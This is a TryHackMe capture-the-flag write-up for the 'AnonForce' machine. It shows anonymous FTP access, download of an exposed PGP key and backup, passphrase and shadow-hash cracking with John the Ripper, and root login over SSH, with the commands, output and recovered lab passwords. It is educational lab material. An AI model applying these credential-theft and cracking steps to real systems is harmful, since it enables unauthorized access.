# AnonForce : TryHackMe

> A beginner Linux challenge involving network reconnaissance, web enumeration, credential discovery, SSH access, and privilege escalation.

| Category | Details |
| --- | --- |
| Difficulty | Easy |
| Target | anonforce |
| Skills | hash cracking, Linux, Credential discovery |
| Tools | Nmap, gpg, john the ripper , SSH , ftp |
| Operating System | Linux |

# 1\. Reconnaissance

I started by scanning the target to identify open ports and determine which services were running.

```bash
nmap -A -v <Target-ip>
```

The scan identified two open ports.

```shell
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:192.168.192.10
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxr-xr-x    2 0        0            4096 Aug 11  2019 bin
| drwxr-xr-x    3 0        0            4096 Aug 11  2019 boot
| drwxr-xr-x   17 0        0            3700 Dec 02 23:12 dev
| drwxr-xr-x   85 0        0            4096 Aug 13  2019 etc
| drwxr-xr-x    3 0        0            4096 Aug 11  2019 home
| lrwxrwxrwx    1 0        0              33 Aug 11  2019 initrd.img -> boot/initrd.img-4.4.0-157-generic
| lrwxrwxrwx    1 0        0              33 Aug 11  2019 initrd.img.old -> boot/initrd.img-4.4.0-142-generic
| drwxr-xr-x   19 0        0            4096 Aug 11  2019 lib
| drwxr-xr-x    2 0        0            4096 Aug 11  2019 lib64
| drwx------    2 0        0           16384 Aug 11  2019 lost+found
| drwxr-xr-x    4 0        0            4096 Aug 11  2019 media
| drwxr-xr-x    2 0        0            4096 Feb 26  2019 mnt
| drwxrwxrwx    2 1000     1000         4096 Aug 11  2019 notread [NSE: writeable]
| drwxr-xr-x    2 0        0            4096 Aug 11  2019 opt
| dr-xr-xr-x   93 0        0               0 Dec 02 23:12 proc
| drwx------    3 0        0            4096 Aug 11  2019 root
| drwxr-xr-x   18 0        0             540 Dec 02 23:12 run
| drwxr-xr-x    2 0        0           12288 Aug 11  2019 sbin
| drwxr-xr-x    3 0        0            4096 Aug 11  2019 srv
| dr-xr-xr-x   13 0        0               0 Dec 02 23:12 sys
| drwxrwxrwt    9 0        0            4096 Dec 02 23:17 tmp [NSE: writeable]
| drwxr-xr-x   10 0        0            4096 Aug 11  2019 usr
| drwxr-xr-x   11 0        0            4096 Aug 11  2019 var
| lrwxrwxrwx    1 0        0              30 Aug 11  2019 vmlinuz -> boot/vmlinuz-4.4.0-157-generic
|_lrwxrwxrwx    1 0        0              30 Aug 11  2019 vmlinuz.old -> boot/vmlinuz-4.4.0-142-generic
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 8a:f9:48:3e:11:a1:aa:fc:b7:86:71:d0:2a:f6:24:e7 (RSA)
|   256 73:5d:de:9a:88:6e:64:7a:e1:87:ec:65:ae:11:93:e3 (ECDSA)
|_  256 56:f9:9f:24:f1:52:fc:16:b7:7b:a3:e2:4f:17:b4:ea (ED25519)
```

The scan revealed two open ports. FTP (21/tcp) was running vsftpd 3.0.3 and allowed anonymous login, exposing the server's directory structure and a writable `notread` directory. SSH (22/tcp) was running OpenSSH 7.2p2 on Ubuntu, providing a potential route for remote access.

## **2\. FTP Enumeration and File Discovery**

I connected to the FTP service using anonymous authentication, which allowed me to access the server without providing a username or password. I listed the available directories and discovered a writable directory named `notread`. Inside it, I found two files: `backup.pgp` and `private.asc`.

I downloaded both files for further analysis. The private key could potentially be used to decrypt the encrypted backup, so I investigated it further.

![FTP enumeration showing backup and private key files](../images/anonforce/105d1b98-187b-42d5-94b3-076b51185ba4.png)

```shell
ftp> cd notread
250 Directory successfully changed.
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rwxrwxrwx    1 1000     1000          524 Aug 11  2019 backup.pgp
-rwxrwxrwx    1 1000     1000         3762 Aug 11  2019 private.asc
226 Directory send OK.
ftp> get backup.pgp
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for backup.pgp (524 bytes).
226 Transfer complete.
524 bytes received in 0.0002 seconds (3.2509 Mbytes/s)
ftp> get private.asc
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for private.asc (3762 bytes).
226 Transfer complete.
3762 bytes received in 1.0273 seconds (3.5760 kbytes/s)
ftp> quit
```

# 3\. File Analysis

I examined the downloaded files and found that `private.asc` contained an ASCII-armored PGP private key associated with `melodias@anonforce.nsa`, while `backup.pgp` contained encrypted data. Since the backup could not be read directly, I identified the private key as necessary for decrypting it.

```shell
 >....                                                                                               
HmI+OZkIpoBmKrJyMOX7JBBODNcUOcsH/0l4KRgudBX6NuxBHbaaZwmSoyonL+d/
ui15fKVdc1bOK9zwmNKCNMcmEM073HwpRswZgrlMeinTV7MJa6qa01k+CvzU+eFG
yeEFI7a/bpwNr0iZf/k/nvCAHavnIn6TjbGyfz6aw1vkmHgTuLCmSeBUN+DexOjb
HYDjUHoUDZ+bZsdWaum6n7CfhnRNES47oEWzRLZ0Qn+qZue95Fjaq2Wt/BLkLVcV
fDZjsqJhQNKuWRQ2YpZ4IPZOVnEC378FrWzXazy3vKdImnxJe9H2Fblw2KNywRce
sBvx/HyCWLNCQCT1/MVaRTYBLYtZ8ySAd4qlQKKLWYbN3zPQaDmfSKQH/i9yC0FN
cVJYwdagepQPWuETN641ngqn7pQBxq8yfbCoTT9+SENPOMfj8sfShWyoMw43gN79
0ZduyHnPPO4TFs/GZrxLuflAVMrPEkQeK67WheygdxDNH2QgnrbcLpFGrI9AbHQF
PU3EhFxUvvo5AhYNqfERsg71VSGTJiOJKcicLCop2YjRFh23KTllpCdB+wDo7l4q
lBPg1O2LnmFaYnJ6j7HcwJ824dfFOQGqc0nr+Ev6kFw3hr3uZeLcFH7HmSgeSah0
4baXLdqx/oU1y2EWsMtgxvgvMv+7AV/pH8m3ii+Z2OHvGdYaA/oBpkj8A0tADwM7
v2OQ3yKJL8S8Bbq0ImFub25mb3JjZSA8bWVsb2RpYXNAYW5vbmZvcmNlLm5zYT6I
XgQTEQgABgUCXVDlvQAKCRC5LNHygK2Cwu1gAP4ydadlQ8guYh1a8MearxuTj206
NV+qu7R7/+W5oEjaOgD+O6Kd1DvwPNdtDoVCDwooio5w2jpy6QpRDouUB9FWjOW4
zARdUOW9EAIAlJT+wJXzuF7ihlQrODb8gaXdCgNJtMI53Th0TUiM+OMduLy30ztB
q7nlozzKkUSxzvMyyUvwVzvwR6OsqYzfOwH9FT1dYXKttDBFtoro4d4QcLYTcAVo
bSnT1zp3SRmWge5bISyblr/c+lsgzV4/0gRIldYJz5tBC3oPEsocuaQozAIAiFTC
O1wkD1KE1FI8dDpBmYAiH8It1YRN8WpjI/f40XZDIq7ulZEPfXh3u7wTFOKNn75B
HPThCe2q0krcdZBmsIheBBgRCAAGBQJdUOW9AAoJELks0fKArYLCNqUBAJEvBOqO
Um8ze0LI7MiExxECea560p1r7WmEbKuKBeOPAPoDWDbsWSZpUq7Qj9CWla/vkGUs
3ELdayAA8xm2L+QD7Q===Wwny" | base64 -d
```

![Decoding base64 PGP key details](../images/anonforce/5379dd2e-fa9f-4d16-a842-5ea985e91b9e.jpg)

```shell
echo 'PG1lbG9kaWFzQGFub25mb3JjZS5uc2E+' | base64 -d
```

`melodias@anonforce.nsa`

# 4\. Cracking the PGP Private Key Passphrase

> `What is GPG?`
>
> `GPG (GNU Privacy Guard) is a command-line tool used to encrypt and decrypt files, manage cryptographic keys, and create digital signatures. It uses public-key cryptography to protect information. In this challenge, I used GPG to import the recovered PGP private key and decrypt the encrypted backup file (backup.pgp).`

The private key was protected by a passphrase, so I used John the Ripper to crack it with the `rockyou.txt` wordlist. The attempt successfully recovered the passphrase:

`xbox360`

```shell
❯ gpg2john private.asc > pgp.hash
File private.asc

❯ john pgp.hash --wordlist=/usr/share/dict/rockyou.txt
Warning: detected hash type "gpg", but the string is also recognized as "gpg-opencl"
Use the "--format=gpg-opencl" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (gpg, OpenPGP / GnuPG Secret Key [32/64])
Cost 1 (s2k-count) is 65536 for all loaded hashes
Cost 2 (hash algorithm [1:MD5 2:SHA1 3:RIPEMD160 8:SHA256 9:SHA384 10:SHA512 11:SHA224]) is 2 for all loaded hashes
Cost 3 (cipher algorithm [1:IDEA 2:3DES 3:CAST5 4:Blowfish 7:AES128 8:AES192 9:AES256 10:Twofish 11:Camellia128 12:Camellia192 13:Camellia256]) is 9 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
xbox360          (anonforce)
1g 0:00:00:00 DONE (2026-12-03 10:36) 2.040g/s 1910p/s 1910c/s 1910C/s xbox360..yourmom
Use the "--show" option to display all of the cracked passwords reliably
Session completed
❯ ls
backup.pgp  nmap.txt  pgp.hash  private.asc  username.txt
❯ john --show pgp.hash
anonforce:xbox360:::anonforce <melodias@anonforce.nsa>::private.asc

1 password hash cracked, 0 left
```

I could now use this passphrase to import the private key and decrypt the backup file.

# 5\. Importing the Key and Decrypting the Backup

After recovering the PGP private key's passphrase, I imported the key into GPG using:

```bash
gpg --import private.asc
```

I then verified that the secret key had been imported successfully:

```bash
gpg --list-secret-keys
```

The output identified the key owner as `anonforce <melodias@anonforce.nsa>`.

Next, I used the imported private key to decrypt the backup:

```bash
gpg --output backup_decrypted --decrypt backup.pgp
```

This generated a new file named `backup_decrypted`, which contained the decrypted data. On examining its contents, I discovered password hashes that could be used for further investigation.

```shell
❯ gpg --import private.asc
gpg: key B92CD1F280AD82C2: "anonforce <melodias@anonforce.nsa>" not changed
gpg: key B92CD1F280AD82C2: secret key imported
gpg: key B92CD1F280AD82C2: "anonforce <melodias@anonforce.nsa>" not changed
gpg: Total number processed: 2
gpg:              unchanged: 2
gpg:       secret keys read: 1
gpg:   secret keys imported: 1
❯ gpg --list-secret-keys
/home/abrham/.gnupg/pubring.kbx
-------------------------------
sec   dsa2048 2019-08-12 [SCA]
      4D2E29E1DEADDB9BC160BD88B92CD1F280AD82C2
uid           [ unknown] anonforce <melodias@anonforce.nsa>
ssb   elg512 2019-08-12 [E]

❯ gpg --output backup_decrypted --decrypt backup.pgp
gpg: encrypted with elg512 key, ID AA6268D1E6612967, created 2019-08-12
      "anonforce <melodias@anonforce.nsa>"
gpg: WARNING: cipher algorithm CAST5 not found in recipient preferences
```

# 6\. Analyzing the Decrypted Backup

After decrypting the backup, I examined its contents and discovered what appeared to be a Linux `/etc/shadow` file. It contained password hashes for several system accounts, including `root` and `melodias`.

Two entries caught my attention:

```text
root$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:...
melodias:$1$xDhc6S6G$IQHUW5ZtMkBQ5pUMjEQtL1:...
```

The hashes use different formats:

- `$6$` indicates SHA-512 crypt, used for the root account.
- `$1$` indicates MD5 crypt, used for the melodias account.

These are password hashes, not plaintext passwords. I extracted the two entries into a separate file so I could attempt to crack them using John the Ripper.

```shell
❯ cat backup_decrypted
root$6$07nYFaYf$F4VMaegmz7dKjsTukBLh6cP01iMmL7CiQDt1ycIm6a.bsOIBp0DwXVb9XI2EtULXJzBtaMZMNd2tV4uob5RVM0:18120:0:99999:7:::
daemon:*:17953:0:99999:7:::
bin:*:17953:0:99999:7:::
sys:*:17953:0:99999:7:::
sync:*:17953:0:99999:7:::
games:*:17953:0:99999:7:::
man:*:17953:0:99999:7:::
lp:*:17953:0:99999:7:::
mail:*:17953:0:99999:7:::
news:*:17953:0:99999:7:::
uucp:*:17953:0:99999:7:::
proxy:*:17953:0:99999:7:::
www-data:*:17953:0:99999:7:::
backup:*:17953:0:99999:7:::
list:*:17953:0:99999:7:::
irc:*:17953:0:99999:7:::
gnats:*:17953:0:99999:7:::
nobody:*:17953:0:99999:7:::
systemd-timesync:*:17953:0:99999:7:::
systemd-network:*:17953:0:99999:7:::
systemd-resolve:*:17953:0:99999:7:::
systemd-bus-proxy:*:17953:0:99999:7:::
syslog:*:17953:0:99999:7:::
_apt:*:17953:0:99999:7:::
messagebus:*:18120:0:99999:7:::
uuidd:*:18120:0:99999:7:::
melodias:$1$xDhc6S6G$IQHUW5ZtMkBQ5pUMjEQtL1:18120:0:99999:7:::
sshd:*:18120:0:99999:7:::
ftp:*:18120:0:99999:7:::%    
```

# 7\. Cracking the Password Hashes

I extracted the password hashes for the `root` and `melodias` accounts from the decrypted backup into a separate file:

```bash
grep -E '^(root|melodias):' backup_decrypted > hashes.txt
```

Next, I used John the Ripper with the `rockyou.txt` wordlist to attempt to crack the hashes:

```bash
john hashes.txt --wordlist=/usr/share/dict/rockyou.txt
```

John detected two different hash formats. It loaded the root account's SHA-512 hash and successfully recovered its password:

```text
hikari (root)
```

I verified the result using:

```bash
john --show hashes.txt
```

After that, I attempted to crack the `melodias` account's MD5 hash separately:

```bash
john --format=md5crypt hashes.txt --wordlist=/usr/share/dict/rockyou.txt
```

However, John could not recover the melodias password using the supplied wordlist. The root password was successfully recovered as `hikari`.

![Cracking root password hash with John the Ripper](../images/anonforce/8d8b842c-4e2c-45ab-a0f3-43d2dda27c75.png)

# 8\. SSH Access and Flag Retrieval

After successfully cracking the root password, I attempted to log in to the target through SSH:

```bash
ssh root@<Target-ip>
```

The password `hikari` worked, and I successfully logged in as `root`. This gave me full access to the machine directly, without needing a separate privilege-escalation exploit. I then retrieved both the user and root flags.

I first checked the root directory and retrieved the root flag:

```bash
ls
cat root.txt
```

**Root flag:**

```text
flag{hidden}
```

I also navigated to `/home/melodias` and found the user flag:

```bash
cd /home/melodias
cat user.txt
```

**User flag:**

```text
flag{hidden}
```

With both flags retrieved, I successfully completed the machine.

![SSH root access and retrieving user and root flags](../images/anonforce/d012555d-c562-4eb7-b9e9-2d2a1657a577.jpg)

# 9\. Conclusion

I successfully completed the machine by exploiting anonymous FTP access to discover sensitive files. The exposed PGP private key was protected by a passphrase, which I recovered using John the Ripper. I then imported the key into GPG and decrypted the backup file, revealing password hashes for the system accounts.

After cracking the root password hash, I used the recovered credentials to log in through SSH as root. This gave me full access to the machine, allowing me to retrieve both the user and root flags.

The machine demonstrated how poorly secured services and exposed backup files can lead to a complete system compromise.

# 10\. Lessons Learned

- **FTP Enumeration:** Anonymous FTP access can expose sensitive files and directories that should never be publicly accessible.
- **File Analysis:** Examining downloaded files and identifying their formats can reveal useful information, such as private keys and encrypted backups.
- **PGP and GPG:** Understanding public-key cryptography and using GPG to import keys and decrypt files is valuable during security assessments.
- **Password Cracking:** John the Ripper can recover weak passwords from password-protected keys and Linux password hashes using wordlists.
- **Linux Password Hashes:** The `/etc/shadow` format contains password hashes, and recognizing formats such as SHA-512 crypt (`$6$`) and MD5 crypt (`$1$`) helps determine the appropriate cracking method.
- **Credential Reuse:** Recovered passwords should be tested carefully against relevant services, as weak or reused credentials can provide direct access to a system.

Overall, this machine improved my understanding of FTP enumeration, cryptographic key analysis, password cracking, and remote access through SSH.
